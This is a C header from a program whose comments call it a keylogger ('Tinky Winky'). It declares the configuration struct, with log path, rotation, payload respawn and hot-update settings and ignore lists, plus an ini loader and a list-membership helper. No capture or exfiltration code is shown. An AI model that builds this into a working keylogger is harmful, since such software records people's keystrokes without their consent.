/* Tinky Winky - configuration module (interface).
 *
 * Owns everything about tinky.ini: the parsed shape, the parser, and the
 * case-insensitive membership test used by the keylogger's filters.
 */
#ifndef TINKY_CONFIG_H
#define TINKY_CONFIG_H

#include "tinky.h"

typedef struct tinky_config {
    wchar_t path[TINKY_PATH];               /* absolute log file path         */
    DWORD   max_kb;                         /* rotate above this, 0 = never   */
    DWORD   flush_ms;                       /* idle time before a block ends  */
    DWORD   restart_ms;                     /* payload respawn delay          */
    BOOL    hot_update;                     /* restart payload when replaced  */
    BOOL    capture_modifiers;              /* log [SHIFT] / [CTRL] alone     */
    wchar_t ignore_processes[TINKY_LIST];   /* comma separated, may be empty  */
    wchar_t ignore_users[TINKY_LIST];
} tinky_config;

/* Fills cfg with defaults, then with whatever ini provides. A missing ini is
 * not an error: the defaults are the documented behaviour. Values are clamped
 * to the ranges declared in tinky.h. */
void config_load(tinky_config *cfg, const wchar_t *ini, const wchar_t *base);

/* Case-insensitive membership test over a comma separated list. Scans in place:
 * no copy, so a long list is never truncated. */
BOOL list_has(const wchar_t *list, const wchar_t *item);

#endif /* TINKY_CONFIG_H */
